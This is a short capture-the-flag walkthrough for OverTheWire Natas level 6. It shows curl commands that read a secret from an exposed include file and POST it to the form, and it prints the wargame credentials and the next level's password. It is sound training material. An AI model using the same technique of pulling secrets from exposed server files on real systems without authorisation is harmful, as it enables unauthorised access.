# How to solve
Searching for the secret in the source code we found a file in the folder `includes/` that is named `secret.inc` and in there resides the secret, from now on we need to `POST` the secret and submit it
# Commands used
The command to view the content of `includes/secret.inc`:

``` shell
./scripts/curl_script.sh 6 7mhjtShJAcld2NYbKHEadnhEwRn2P8VT "" includes/secret.inc
```

and its output was:

``` inc
<?
$secret = "FOEIUWGHFEEUHOFUOIU";
?>
```

So, after this we needed to POST it:

``` shell
curl -u natas6:7mhjtShJAcld2NYbKHEadnhEwRn2P8VT \
  -X POST \
  -d "secret=FOEIUWGHFEEUHOFUOIU&submit=Submit" \
  http://natas6.natas.labs.overthewire.org/
```

and the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas6", "pass": "7mhjtShJAcld2NYbKHEadnhEwRn2P8VT" };</script></head>
<body>
<h1>natas6</h1>
<div id="content">

Access granted. The password for natas7 is B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0
<form method=post>
Input secret: <input name=secret><br>
<input type=submit name=submit>
</form>

<div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```

# Password for the next level
B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0
